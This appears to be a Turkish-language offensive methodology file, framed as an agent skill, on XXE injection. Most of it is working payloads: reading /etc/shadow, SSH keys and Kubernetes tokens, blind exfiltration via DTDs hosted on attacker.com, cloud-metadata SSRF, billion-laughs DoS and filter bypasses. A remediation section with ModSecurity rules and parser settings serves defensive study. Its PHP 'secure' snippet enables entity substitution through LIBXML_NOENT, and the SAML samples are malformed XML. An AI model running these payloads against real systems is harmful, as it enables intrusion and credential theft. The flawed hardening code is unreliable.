---
name: offensive-xxe
description: "offensive-xxe yetenek ve analiz rehberi."
---
## Tam Metodoloji

# XML External Entity (XXE) Injection

## Kestirme Yol

- XML verisi gönderebileceğin veri giriş noktalarını bul.
- Giriş noktasının klasik XXE mi blind XXE mi adayı olduğunu belirle. Uç nokta (endpoint), ayrıştırılmış XML verisini HTTP yanıtında döndürüyorsa klasik XXE'ye karşı savunmasız olabilir. Uç nokta sonuç döndürmüyorsa blind XXE'ye karşı yine savunmasız olabilir; testlerin için bir callback dinleyicisi kur.
- Ayrıştırıcının yanlış yapılandırılmış olup olmadığını görmek için birkaç test payload'ı dene. Klasik XXE durumunda, ayrıştırıcının harici varlıkları (external entity) işleyip işlemediğini kontrol edebilirsin. Blind XXE durumunda, sunucunun callback dinleyicine istek göndermesini sağlayıp outbound etkileşimi tetikleyebildiğini gör.
- /etc/hostname gibi yaygın bir sistem dosyasını dışarı sızdırmayı (exfiltrate) dene.
- /etc/shadow veya ~/.bash_history gibi daha hassas sistem dosyalarını da almayı deneyebilirsin.
- Basit bir XXE payload'ıyla dosyanın tamamını sızdıramıyorsan, alternatif bir veri sızdırma yöntemi kullanmayı dene.
- XXE kullanarak SSRF saldırısı başlatabilir misin bak.

## Mekanizmalar

XML External Entity (XXE), XML ayrıştırıcıların XML belgeleri içindeki harici varlık referanslarını işlediği durumlarda ortaya çıkan bir güvenlik açığıdır. XXE saldırıları XML girdisini işleyen uygulamaları hedefler ve şunlara yol açabilir:

- Gizli dosya ve verilerin ifşa olması
- Sunucu tarafı istek sahteciliği (SSRF)
- Hizmet reddi (DoS) saldırıları
- Bazı durumlarda uzaktan kod çalıştırma (RCE)

```mermaid
flowchart TD
    A[XXE Vulnerability] --> B[File Disclosure]
    A --> C[SSRF]
    A --> D[Denial of Service]
    A --> E[Remote Code Execution]

    B -->|"Access to"| B1[System Files]
    B -->|"Access to"| B2[Application Configs]
    B -->|"Access to"| B3[Database Credentials]

    C -->|"Access to"| C1[Internal Services]
    C -->|"Access to"| C2[Cloud Metadata]
    C -->|"Access to"| C3[External Resources]

    D -->|"Via"| D1[Billion Laughs]
    D -->|"Via"| D2[Quadratic Blowup]
    D -->|"Via"| D3[External Resource DoS]

    E -->|"Via"| E1[PHP Expect]
    E -->|"Via"| E2[Java Deserialization]
```

XXE güvenlik açıkları, harici kaynaklara atıfta bulunabilen varlıkların tanımlanmasına izin veren XML'in Belge Tip Tanımlaması (DTD) özelliğinden doğar. Savunmasız bir XML ayrıştırıcısı bu varlıkları işlediğinde harici kaynakları çeker ve sonucun içine katar; bu da hassas bilgilerin ifşa olmasına yol açabilir.

Pratikte XXE'den tam teşekküllü uzaktan kod çalıştırma (RCE) nadiren doğrudan çıkar; genellikle PHP'nin `expect://` sarmalayıcısı veya Java deserialization sink'leri gibi dile özgü gadget'ların erişilmesini gerektirir — XXE bunlara sadece kapıyı açar.

```mermaid
sequenceDiagram
    actor A as Attacker
    participant C as Client
    participant S as Server
    participant X as XML Parser
    participant FS as File System

    A->>C: Craft malicious XML with XXE payload
    C->>S: Submit XML document
    S->>X: Pass XML for parsing
    X->>FS: Resolve external entity reference
    FS->>X: Return sensitive file content
    X->>S: Include file content in parsed result
    S->>C: Return response with sensitive data
    C->>A: Attacker views sensitive data
```

XXE saldırı türleri şunlardır:

- **Klasik XXE**: Yanıtlarda görünen verinin doğrudan çıkarılması
- **Blind XXE**: Doğrudan çıktı yoktur, ancak veri bant dışı (out-of-band) tekniklerle sızdırılabilir
- **Hata temelli XXE**: Hata mesajlarından yararlanarak veri çıkarılması
- **XInclude temelli XXE**: Doğrudan DTD erişimi kısıtlandığında XInclude kullanılması

```mermaid
flowchart LR
    A[XXE Attack Types] --> B[Classic XXE]
    A --> C[Blind XXE]
    A --> D[Error-based XXE]
    A --> E[XInclude-based XXE]

    B -->|"Direct Output"| B1[Response contains file content]
    C -->|"Out-of-Band"| C1[Data exfiltration via callbacks]
    D -->|"Error Messages"| D1[Data in error output]
    E -->|"XInclude"| E1[Alternative to DTD]
```

## Hunt

### XXE Güvenlik Açıklarının Bulunması

#### Ek Keşif Yöntemleri

- İçerik tipini "application/json"/"application/x-www-form-urlencoded" değerinden "application/xml" değerine çevir
- docx/xlsx/pdf/zip kabul eden dosya yüklemelerini kontrol et — paketi aç ve XML dosyalarının içine XML kodu ekle
- SVG dosyu yüklemelerini XML enjeksiyonu için test et
- RSS beslemesi (feed) fonksiyonlarını XML enjeksiyonu için kontrol et
- /soap API uç noktalarını fuzz et
- SSO entegrasyon noktalarını SAML istek/yanıtlarında XML enjeksiyonu için test et

#### XML Enjeksiyon Noktalarının Tespiti

```mermaid
flowchart TD
    A[XML Injection Points] --> B[API Endpoints]
    A --> C[File Uploads]
    A --> D[Format Conversion]
    A --> E[Legacy Interfaces]
    A --> F[Hidden XML Parsers]
    A --> G[Content-Type Conversion]

    B --> B1[REST APIs]
    B --> B2[GraphQL]

    C --> C1[XML Files]
    C --> C2[DOCX/XLSX]
    C --> C3[SVG Images]
    C --> C4[PDF Files]

    D --> D1[JSON to XML]
    D --> D2[CSV to XML]

    E --> E1[SOAP]
    E --> E2[XML-RPC]
    E --> E3[SAML]

    F --> F1[Hidden Parameters]
    F --> F2[Legacy Code]

    G --> G1[JSON endpoints accepting XML]
```

- **API Uç Noktaları**: XML verisi kabul eden uç noktaları ara
- **Dosya Yüklemeleri**: XML tabanlı dosyaları kabul eden özellikler (DOCX, SVG, XML vb.)
- **Format Dönüşümü**: XML formatına/den dönüşüm yapan servisler
- **Eski (Legacy) Arayüzler**: SOAP web servisleri, XML-RPC
- **Gizli XML Ayrıştırıcıları**: Arka planda XML olarak işleniyor olabilecek parametreleri ara
- **İçerik Tipi Dönüşümü**: JSON kabul eden ama doğru Content-Type ile XML de işleyebilecek uç noktalar

#### Temel XXE Kalıplarının Testi

Her potansiyel enjeksiyon noktasını basit payload'larla test et:

- **Klasik XXE (dosya çekme)**:

  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE test [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
  ]>
  <root>&xxe;</root>
  ```

  veya

  ```xml
  <!DOCTYPE ase [ <!ENTITY %test SYSTEM "http://sib.com/sib"> %test; ]>
  <example>&test;</example>
  ```

- **Blind XXE (bant dışı tespit)**:

  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE test [
    <!ENTITY % xxe SYSTEM "http://attacker-server.com/malicious.dtd">
    %xxe;
  ]>
  <root>test</root>
  ```

- **XInclude saldırısı** (DTD tanımlanamadığında):
  ```xml
  <root xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///etc/passwd"/>
  </root>
  ```

#### Billion Laughs Saldırısı Adımları

1. İsteği proxy aracında yakala
2. Repeater'a gönder ve gövdeyi (body) XML formatına çevir
3. Accept başlığını kontrol et ve gerekirse Application/xml olarak değiştir
4. Doğrudan XML girdisi mümkün değilse JSON'u XML'e çevir
5. billion laughs payload'ını XML etiketleri arasına yerleştir
6. DoS yoğunluğunu kontrol etmek için varlık referanslarını (lol1'den lol9'a) ayarla

#### Alternatif XML Formatlarının Kontrolü

- **SVG dosyaları**:

  ```xml
  <?xml version="1.0" standalone="yes"?>
  <!DOCTYPE test [
    <!ENTITY xxe SYSTEM "file:///etc/hostname" >
  ]>
  <svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
    <text font-size="16" x="0" y="16">&xxe;</text>
  </svg>
  ```

  veya

  ```xml
  <?xml version="1.0" encoding="UTF-8"?>
  <!DOCTYPE example [
    <!ENTITY test SYSTEM "file:///etc/shadow">
  ]>
  <svg width="500" height="500">
    <circle cx="50" cy="50" r="40" fill="blue" />
    <text font-size="16" x="0" y="16">&test;</text>
  </svg>
  ```

- **DOCX/XLSX dosyaları**: İç XML dosyalarını değiştir (ör. word/document.xml)
- **SOAP mesajları**: SOAP zarfında (envelope) XXE'yi test et

#### SAML 2.0 XXE Testi

SAML assertion'ları XXE için başlıca hedeftir. Hem istekleri hem yanıtları test et:

**AuthnRequest XXE:**

```xml
<samlp:AuthnRequest
  xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"
  xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion"
  ID="_xxe" Version="2.0" IssueInstant="2025-01-01T00:00:00Z">
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <saml:Issuer>&xxe;</saml:Issuer>
</samlp:AuthnRequest>
```

**Response Assertion XXE:**

```xml
<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol">
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://attacker.com/exfil">]>
  <saml:Assertion>
    <saml:AttributeValue>&xxe;</saml:AttributeValue>
  </saml:Assertion>
</samlp:Response>
```

**Şifreli Assertion XXE (Response Wrapping):**

```xml
<!-- Inject XXE before encryption, Service Provider decrypts and processes -->
<saml:EncryptedAssertion>
  <!DOCTYPE root [<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd"> %dtd;]>
  <EncryptedData>...</EncryptedData>
</saml:EncryptedAssertion>
```

#### E-kitap Formatı İstismarı (EPUB)

EPUB dosyaları XML içeren ZIP arşivleridir. Kütüphane yönetim sistemlerini ve e-okuyucu uygulamaları hedefle:

```xml
<!-- content.opf inside EPUB -->
<?xml version="1.0"?>
<!DOCTYPE package [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0">
  <metadata>
    <dc:title>&xxe;</dc:title>
  </metadata>
</package>
```

**Saldırı akışı:**

1. Meşru bir EPUB dosyası oluştur
2. İçeriğini çıkar (bu bir ZIP'tir)
3. XXE'yi `META-INF/container.xml` veya `content.opf` içine ekle
4. Yeniden ZIP'le ve hedefe yükle (kütüphane sistemleri, e-ticaret platformları)

#### Apple Universal Links XXE

iOS derin bağlantı (deep linking) yapılandırma dosyaları:

```xml
<!-- apple-app-site-association generated from XML -->
<?xml version="1.0"?>
<!DOCTYPE config [
  <!ENTITY xxe SYSTEM "file:///var/mobile/Containers/Data/Application/config.plist">
]>
<config>
  <applinks>&xxe;</applinks>
</config>
```

### İleri Düzey XXE Avı

#### Parametre Varlığı (Parameter Entity) Testi

```xml
<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">
  %eval;
  %exfil;
]>
<data>test</data>
```

#### Hata Temelli XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE data [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
<data>test</data>
```

#### İçerik Tipi Manipülasyonu ile XXE

Content-Type başlığını şu değerden değiştirmeyi dene:

```
Content-Type: application/json
```

şu değerlere:

```
Content-Type: application/xml
```

veya:

```
Content-Type: text/xml
```

## Zincirleme ve Yükseltme

### Cloud-Native ve Kubernetes XXE

#### Kubernetes Admission Webhook XXE

ValidatingWebhookConfiguration ve MutatingWebhookConfiguration XML formatında istekler alır:

```yaml
# Vulnerable admission webhook
apiVersion: v1
kind: Pod
metadata:
  name: evil-pod
  annotations:
    # Webhook receives and parses this XML
    config: |
      <?xml version="1.0"?>
      <!DOCTYPE root [
        <!ENTITY xxe SYSTEM "file:///var/run/secrets/kubernetes.io/serviceaccount/token">
      ]>
      <config>&xxe;</config>
```

**İstismar akışı:**

```bash
# 1. Create pod with XXE payload in annotation
kubectl apply -f evil-pod.yaml

# 2. Admission webhook receives XML, processes with vulnerable parser
# 3. Service account token exfiltrated

# 4. Use token for privilege escalation
curl -k https://kubernetes.default.svc/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $(cat token)"
```

**ConfigMap XXE:**

```yaml
apiVersion: v1
kind: ConfigMap
metadata:
  name: xxe-config
data:
  config.xml: |
    <?xml version="1.0"?>
    <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/kubernetes/manifests/kube-apiserver.yaml">]>
    <config>&xxe;</config>
```

#### CI/CD Hattında XXE

**Jenkins XML Yapılandırma Ayrıştırma:**

```xml
<!-- config.xml for Jenkins job -->
<?xml version="1.0"?>
<!DOCTYPE project [
  <!ENTITY xxe SYSTEM "file:///var/jenkins_home/secrets/master.key">
]>
<project>
  <description>&xxe;</description>
</project>
```

**GitLab CI Artifact İşleme:**

```yaml
# .gitlab-ci.yml
test:
  script:
    - echo '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY xxe SYSTEM "file:///etc/gitlab-runner/config.toml">]><root>&xxe;</root>' > report.xml
  artifacts:
    reports:
      junit: report.xml # Parsed by GitLab
```

**GitHub Actions Workflow:**

```yaml
# Vulnerable action that processes XML artifacts
- name: Parse XML Report
  uses: vulnerable/xml-parser@v1
  with:
    xml-file: |
      <?xml version="1.0"?>
      <!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///home/runner/.ssh/id_rsa">]>
      <testsuites>&xxe;</testsuites>
```

**Maven/Gradle Bağımlılık Karışıklığı (Dependency Confusion):**

```xml
<!-- malicious pom.xml in supply chain -->
<?xml version="1.0"?>
<!DOCTYPE project [
  <!ENTITY xxe SYSTEM "http://attacker.com/exfil?data=">
]>
<project>
  <modelVersion>4.0.0</modelVersion>
  <name>&xxe;</name>
</project>
```

### Ayrıştırıcı Yanlış Yapılandırmaları

- **DTD İşleme Açık**: DTD işleme açık bırakılmış XML ayrıştırıcıları
- **Harici Varlık Çözümleme**: Harici varlık referanslarına izin veren ayrıştırıcılar
- **XInclude Desteği**: XInclude ifadelerinin işlenmesinin açık olması
- **Varlık Doğrulamasının Eksikliği**: Varlık genişlemesinin doğrulanmaması

### XXE ile Dosya İfşası

- **Yerel Dosya Erişimi**: Hassas sistem dosyalarının okunması
  - `/etc/passwd` (Unix kullanıcı bilgileri)
  - `/etc/shadow` (Linux'ta şifre hash'leri)
  - `C:\Windows\system32\drivers\etc\hosts` (Windows hosts dosyası)
  - Uygulama yapılandırma dosyaları
  - Kaynak kod dosyaları
  - Veritabanı kimlik bilgileri

### XXE ile SSRF

```mermaid
sequenceDiagram
    actor A as Attacker
    participant S as Vulnerable Server
    participant I as Internal Service
    participant C as Cloud Metadata

    A->>S: Submit XXE payload targeting internal service
    S->>I: Make request to internal service
    I->>S: Return internal service response
    S->>A: Return parsed result with internal data

    A->>S: Submit XXE payload targeting cloud metadata
    S->>C: Request cloud metadata (169.254.169.254)
    C->>S: Return sensitive cloud information
    S->>A: Return parsed result with cloud data
```

- **İç Ağ Erişimi**: İç sistemlerin taranması
- **Cloud Metadata Erişimi**: Metadata servislerine erişim

  **AWS IMDSv2** (Token temelli, XXE ile zor):

  ```xml
  <!-- IMDSv1 still works in legacy environments -->
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/role-name">]>

  <!-- IMDSv2 requires PUT request for token first -->
  <!-- Most XML parsers can't make PUT requests, limiting XXE exploitation -->
  ```

  **Azure Instance Metadata**:

  ```xml
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/metadata/instance?api-version=2021-02-01">]>
  <!-- Requires Metadata: true header, may fail in XXE -->
  ```

  **GCP Metadata v2 (2024+)**:

  ```xml
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token">]>
  <!-- Now requires Metadata-Flavor: Google header -->
  <!-- Classic XXE can't set custom headers, use SSRF chain -->
  ```

  **Başlık korumasına sahip metadata için çözümler:**

  ```xml
  <!-- Use jar:// protocol (Java) to bypass some restrictions -->
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "jar:http://metadata.google.internal!/computeMetadata/v1/instance/hostname">]>

  <!-- Or chain with open redirect on same domain -->
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://vulnerable-app.com/redirect?url=http://169.254.169.254/latest/meta-data/">]>
  ```

### Hizmet Reddi (DoS)

- **Billion Laughs Saldırısı**: Üstel varlık genişlemesi

  ```xml
  <!DOCTYPE data [
    <!ENTITY lol "lol">
    <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
    <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
    <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  ]>
  <data>&lol3;</data>
  ```

- **Quadratic Blowup Saldırısı**: Büyük bir dizgenin tekrarı

  ```xml
  <!DOCTYPE data [
    <!ENTITY a "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa">
  ]>
  <data>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</data>
  ```

- **Harici Kaynak DoS**: Büyük veya hiç bitmeyen harici kaynakların yüklenmesi

## Atlatma Teknikleri

### Filtre Atlatma Teknikleri

- **Büyük/Küçük Harf Varyasyonu**:

  ```xml
  <!docTypE test [ <!ENTity xxe SYSTEM "file:///etc/passwd"> ]>
  ```

- **Alternatif Protokol Şemaları**:

  ```
  file:///
  php://filter/convert.base64-encode/resource=
  gopher://
  jar://
  netdoc://
  ```

- **URL Kodlama**:
  ```xml
  <!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:%2F%2F%2Fetc%2Fpasswd"> ]>
  ```

### CDATA Bölümlerinde XXE

```xml
<![CDATA[<!DOCTYPE data [
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">
%eval;
%exfil;
]>]]>
```

### XML Namespace Üzerinden XXE

```xml
<ns1:root xmlns:ns1="http://example.com">
  <ns1:data xmlns:ns1="http://example.com" xmlns:xi="http://www.w3.org/2001/XInclude">
    <xi:include parse="text" href="file:///etc/passwd"/>
  </ns1:data>
</ns1:root>
```

### XXE İçinde PHP Sarmalayıcısı

```xml
<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=index.php"> ]>
<contacts>
  <contact>
    <name>Jean &xxe; Dupont</name>
    <phone>00 11 22 33 44</phone>
    <address>42 rue du CTF</address>
    <zipcode>75000</zipcode>
    <city>Paris</city>
  </contact>
</contacts>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
<!ELEMENT foo ANY >
<!ENTITY % xxe SYSTEM "php://filter/convert.base64-encode/resource=http://10.0.0.3" >
]>
<foo>&xxe;</foo>
```

## Metodolojiler

### Araçlar

#### XXE Tespit ve İstismar Araçları

- **OWASP ZAP**: XML External Entity tarayıcısı
- **Burp Suite Pro**: XXE tarayıcı eklentisi
- **XXEinjector**: Otomatik XXE test aracı
- **XXE-FTP**: Bant dışı XXE istismar çerçevesi
- **dtd.gen**: XXE sızdırma için DTD üreticisi
- **oxml_sec**: OOXML dosyalarında (docx, xlsx, pptx) XXE test aracı
- **Burp Suite Pro 2025.2+ ("Burp AI")**: tarayıcının bulduğu XXE'yi bant dışı callback'lerle otomatik zincirleyerek triyajı hızlandırır.
- **Semgrep kuralları (java-xxe, python-xxe)**: sertleştirilmemiş XML ayrıştırıcı kullanımını işaretleyen statik analiz.

#### Bant Dışı Test için Kurulum Araçları

- **Interactsh**: Etkileşim toplama sunucusu
- **Burp Collaborator**: Bant dışı veri tespiti için
- **XSS Hunter**: XXE callback'leri için yeniden kullanılabilir
- **SimpleHTTPServer**: Hızlı Python HTTP sunucusu kurulumu

### Test Metodolojileri

```mermaid
flowchart TD
    A[XXE Testing Methodology] --> B[Identify XML Processing Points]
    B --> C[Setup Out-of-Band Detection]
    C --> D[Test Basic XXE Payloads]
    D --> E[Analyze Results]
    E --> F[Exploit Vulnerability]
    F --> G[Expand Attack]

    B --> B1[API Endpoints]
    B --> B2[File Uploads]
    B --> B3[SOAP/Legacy Interfaces]

    C --> C1[Burp Collaborator]
    C --> C2[Custom HTTP Server]
    C --> C3[Interactsh]

    D --> D1[Classic XXE]
    D --> D2[Blind XXE]
    D --> D3[Error-based XXE]
    D --> D4[XInclude Attack]

    E --> E1[Direct Data Exposure]
    E --> E2[HTTP Callbacks]
    E --> E3[Error Messages]

    F --> F1[Local File Reading]
    F --> F2[SSRF]
    F --> F3[Advanced Exfiltration]

    G --> G1[Sensitive Data]
    G --> G2[Internal Network]
    G --> G3[RCE Attempt]
```

#### Temel Test Süreci

1. **XML İşlemeyi Tespit Et**: XML girdisi kabul eden uç noktaları bul
2. **İzleme Kur**: Blind XXE için bant dışı tespiti hazırla
3. **Enjeksiyon Testi**: Temel XXE payload'larıyla test et
4. **Sonuç Analizi**: Doğrudan veri ifşası veya callback olup olmadığını kontrol et
5. **Açık Doğrulaması**: `/etc/hostname` gibi zararsız bir dosyayı okumayı dene

#### İleri Düzey İstismar Teknikleri

##### Veri Sızdırma (Blind XXE için)

```mermaid
sequenceDiagram
    actor A as Attacker
    participant AS as Attacker Server (DTD)
    participant VS as Vulnerable Server
    participant FS as File System

    A->>AS: Host malicious DTD file
    A->>VS: Submit XML with reference to external DTD
    VS->>AS: Request malicious DTD
    AS->>VS: Deliver DTD with file reading & exfiltration
    VS->>FS: Read sensitive file
    Note over VS: Process DTD instructions
    VS->>AS: Make callback with file content in URL
    AS->>A: Log request with exfiltrated data
```

1. Kötü niyetli DTD dosyasını kendi sunucunda barındır:

   ```xml
   <!ENTITY % file SYSTEM "file:///etc/passwd">
   <!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?data=%file;'>">
   %eval;
   %exfil;
   ```

2. DTD'ine referans veren bir XXE payload'ı kullan:
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE data [
     <!ENTITY % dtd SYSTEM "http://attacker.com/malicious.dtd">
     %dtd;
   ]>
   <data>test</data>
   ```

##### DTD ve PHP filter ile Bant Dışı XXE

Payload:

```xml
<?xml version="1.0" ?>
<!DOCTYPE r [
<!ELEMENT r ANY >
<!ENTITY % sp SYSTEM "http://your-attacker-server.com/dtd.xml">
%sp;
%param1;
]>
<r>&exfil;</r>
```

Harici DTD (`http://your-attacker-server.com/dtd.xml`):

```dtd
<!ENTITY % data SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
<!ENTITY % param1 "<!ENTITY exfil SYSTEM 'http://your-attacker-server.com/log.php?data=%data;'>">
```

##### Hata Temelli Sızdırma

1. Hata temelli sızdırma içeren bir kötü niyetli DTD barındır:
   ```xml
   <!ENTITY % file SYSTEM "file:///etc/passwd">
   <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
   %eval;
   %error;
   ```

##### SSRF için XXE

XXE'yi iç istekler tetiklemek için kullan:

```xml
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://internal-service:8080/admin"> ]>
```

##### SOAP İçinde XXE

```xml
<soap:Body><foo><![CDATA[<!DOCTYPE doc [<!ENTITY % dtd SYSTEM "http://x.x.x.x:22/"> %dtd;]><xxx/>]]></foo></soap:Body>
```

##### XXE PoC Örnekleri

```xml
<!DOCTYPE xxe_test [ <!ENTITY xxe_test SYSTEM "file:///etc/passwd"> ]><x>&xxe_test;</x>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE xxe_test [ <!ENTITY xxe_test SYSTEM "file:///etc/passwd"> ]><x>&xxe_test;</x>
```

```xml
<?xml version="1.0" encoding="ISO-8859-1"?><!DOCTYPE xxe_test [<!ELEMENT foo ANY><!ENTITY xxe_test SYSTEM "file:///etc/passwd">]><foo>&xxe_test;</foo>
```

##### Dosya Yükleme Üzerinden XXE (SVG Örneği)

Payload'ı içeren bir SVG dosyası oluştur:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd" > ]>
<svg width="512px" height="512px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
  <text font-size="14" x="0" y="16">&xxe;</text>
</svg>
```

SVG'nin kabul edildiği yere yükle (ör. profil fotoğrafı, yorum eki).

#### Kapsamlı XXE Test Kontrol Listesi

1. **Temel varlık testi**:
   - `file://` protokolü ile dosya erişimini test et
   - `http://` protokolü ile ağ erişimini test et

2. **Veri iletimi**:
   - Anında sonuç veren doğrudan XXE
   - Uzak DTD ile bant dışı XXE
   - Veri çıkarımı için hata temelli XXE

3. **Protokol testi**:
   - Çeşitli protokolleri test et (file, http, https, ftp vb.)
   - Kısıtlı protokol erişimini dene

4. **Format varyasyonları**:
   - SVG yüklemelerinde XXE'yi test et
   - Belge formatlarında XXE'yi test et (DOCX, XLSX, PDF)
   - SOAP/XML-RPC arayüzlerini test et

5. **Atlatmalar**:
   - Karakter kodlama numaralarını dene
   - İç içe varlıklar kullan
   - URL kodlama uygula
   - Namespace manipülasyonlarıyla test et

## Düzeltme Önerileri

- Mümkünse DTD işlemeyi tamamen devre dışı bırak
- Harici varlık çözümlemeyi kapat
- Uygun girdi doğrulamasını uygula
- XXE'yi varsayılan olarak kapatan güvenli XML ayrıştırıcıları kullan
- XML ayrıştırıcılarında yamam yönetimine tabi tut
- Uygun olduğu yerde JSON gibi daha yeni API formatlarını kullan
- **Ağ çıkış (egress) beyaz listesi**: Bant dışı XXE callback'lerini engellemek için XML ayrıştıran sunuculardan giden trafiği kısıtla.
- **API Gateway XML Koruması**: Ağ geçidi katmanında XML tehdit korumasını uygula

### API Gateway XML Tehdit Koruması

#### AWS API Gateway

```yaml
# API Gateway Request Validator
RequestValidator:
  Type: AWS::ApiGateway::RequestValidator
  Properties:
    ValidateRequestBody: true
    ValidateRequestParameters: true

# Lambda authorizer to inspect XML
def lambda_handler(event, context):
    body = event.get('body', '')

    # Block DTD declarations
    if '<!DOCTYPE' in body or '<!ENTITY' in body:
        return {
            'statusCode': 400,
            'body': 'XML DTD not allowed'
        }

    # Size limit
    if len(body) > 100000:  # 100KB
        return {
            'statusCode': 413,
            'body': 'Request too large'
        }
```

#### Kong Gateway

```yaml
plugins:
  - name: xml-threat-protection
    config:
      source_size_limit: 1000000 # 1MB max
      name_size_limit: 255 # Max element name length
      child_count_limit: 100 # Max child elements
      attribute_count_limit: 50 # Max attributes per element
      entity_expansion_limit: 0 # Disable entity expansion
      external_entity_limit: 0 # Disable external entities
      dtd_processing: false # Disable DTD
```

#### Apigee Edge

```xml
<!-- XMLThreatProtection policy -->
<XMLThreatProtection name="XML-Threat-Protection">
  <Source>request</Source>
  <StructureLimits>
    <NodeDepth>10</NodeDepth>
    <AttributeCountPerElement>5</AttributeCountPerElement>
    <NamespaceCountPerElement>3</NamespaceCountPerElement>
    <ChildCount includeComment="true" includeElement="true" includeProcessingInstruction="true" includeText="true">10</ChildCount>
  </StructureLimits>
  <ValueLimits>
    <Text>1000</Text>
    <Attribute>100</Attribute>
    <NamespaceURI>100</NamespaceURI>
    <Comment>500</Comment>
    <ProcessingInstructionData>500</ProcessingInstructionData>
  </ValueLimits>
</XMLThreatProtection>
```

#### Nginx + ModSecurity

```nginx
# ModSecurity rules for XXE
SecRule REQUEST_BODY "@rx <!ENTITY" \
    "id:1000,phase:2,deny,status:403,msg:'XXE Attack Detected'"

SecRule REQUEST_BODY "@rx <!DOCTYPE.*\[" \
    "id:1001,phase:2,deny,status:403,msg:'DTD Declaration Blocked'"
```

### Ayrıştırıcı varsayılan sertleştirmesi (2024-2025)

- **libxml2 ≥ 2.13**: `XML_PARSE_NO_XXE` harici varlık çözümlemeyi varsayılan olarak tamamen kapatır.
- **Python ≥ 3.13**: standart `xml.*` modülleri harici varlıkları yasaklar; yalnızca `feature_external_ges` ile açılır.
- **.NET 8**: proje şablonları `XmlReaderSettings.DtdProcessing = Prohibit` ayarlar.
- **Java 22**: `XMLConstants.FEATURE_SECURE_PROCESSING` etkindir ve `external-general-entities` değeri `false`'tur.

### Cloud metadata nüansı

AWS IMDSv2 artık bir oturum token'ı gerektiriyor. XXE üzerinden metadata'yı istismar etmek için önce `PUT /latest/api/token` ile bir token almalı, sonra sonraki isteklerde bu token'ı `X-aws-ec2-metadata-token` başlığında geçmelisin.

### Güvenli Ayrıştırıcı Yapılandırması (pratik parçacıklar)

```java
// Java (SAX/StAX/DOM)
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);
```

```python
# Python – prefer defusedxml
from defusedxml.ElementTree import fromstring
fromstring(xml_data)
```

```csharp
// .NET
var settings = new XmlReaderSettings
{
    DtdProcessing = DtdProcessing.Prohibit,
    XmlResolver = null
};
using var reader = XmlReader.Create(stream, settings);
```

```go
// Go – standard encoding/xml does not resolve external entities
// but avoid streaming untrusted data into custom resolvers
type Safe struct{ }
```

```php
// PHP – libxml
$old = libxml_disable_entity_loader(true);
$xml = simplexml_load_string($data, "SimpleXMLElement", LIBXML_NONET | LIBXML_NOENT);
libxml_disable_entity_loader($old);
```

